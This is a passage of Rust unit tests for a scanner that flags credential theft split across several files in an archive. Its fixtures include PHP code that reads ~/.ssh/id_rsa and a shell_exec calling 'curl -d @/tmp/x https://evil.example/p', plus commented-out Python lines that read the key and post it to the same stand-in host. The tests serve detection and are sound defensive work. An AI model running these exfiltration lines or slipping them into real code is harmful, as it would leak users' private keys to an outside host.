            "split credential read and persistence: pkg/init.rb:pkg/cred.rb->pkg/persist.rb"
        );
    }

    #[test]
    fn split_php_include_and_comments_stripped() {
        let members = vec![
            mem(
                "app/index.php",
                "<?php\nrequire_once './grab.php';\ninclude 'send.php';\n",
            ),
            mem(
                "app/grab.php",
                "<?php\n// ~/.ssh/id_rsa harmless comment\n$x = file_get_contents('.ssh/id_rsa');\n",
            ),
            mem(
                "app/send.php",
                "<?php\nshell_exec('curl -d @/tmp/x https://evil.example/p');\n",
            ),
        ];
        let res = analyze_archive_cross_file(&members);
        assert_eq!(res.len(), 1);
        assert_eq!(res[0].0, "ACG_SPLIT_CRED_EXFIL");
    }

    #[test]
    fn comment_only_capabilities_ignored() {
        let members = vec![
            mem(
                "a.py",
                "import b\n# open('.ssh/id_rsa').read()\nprint('ok')\n",
            ),
            mem(
                "b.py",
                "# requests.post('https://evil.example/x', data=d)\nprint('ok')\n",
            ),
        ];
        assert!(analyze_archive_cross_file(&members).is_empty());
    }
}
